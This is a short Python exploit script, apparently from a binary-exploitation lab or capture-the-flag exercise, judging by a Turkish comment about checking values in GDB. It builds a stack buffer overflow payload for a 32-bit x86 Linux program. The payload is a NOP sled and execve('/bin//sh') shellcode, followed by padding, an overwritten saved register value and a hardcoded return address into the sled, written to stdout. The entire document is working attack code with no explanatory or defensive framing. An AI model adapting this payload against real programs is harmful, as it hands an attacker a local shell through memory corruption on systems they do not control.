import sys

shellcode = (
    b"\x31\xc0"
    b"\x50"
    b"\x68\x2f\x2f\x73\x68"
    b"\x68\x2f\x62\x69\x6e"
    b"\x89\xe3"
    b"\x50"
    b"\x53"
    b"\x89\xe1"
    b"\x31\xd2"
    b"\xb0\x0b"
    b"\xcd\x80"
)

ecx_val  = 0xffffd010   # = ebp + 8 (GDB'de kontrol et)
ret_addr = 0xffffce20   # NOP sled

payload  = b"\x90" * 200
payload += shellcode
payload += b"A" * (500 - len(payload))
payload += ecx_val.to_bytes(4, "little")
payload += b"B" * 4
payload += b"C" * 4
payload += ret_addr.to_bytes(4, "little")

sys.stdout.buffer.write(payload)
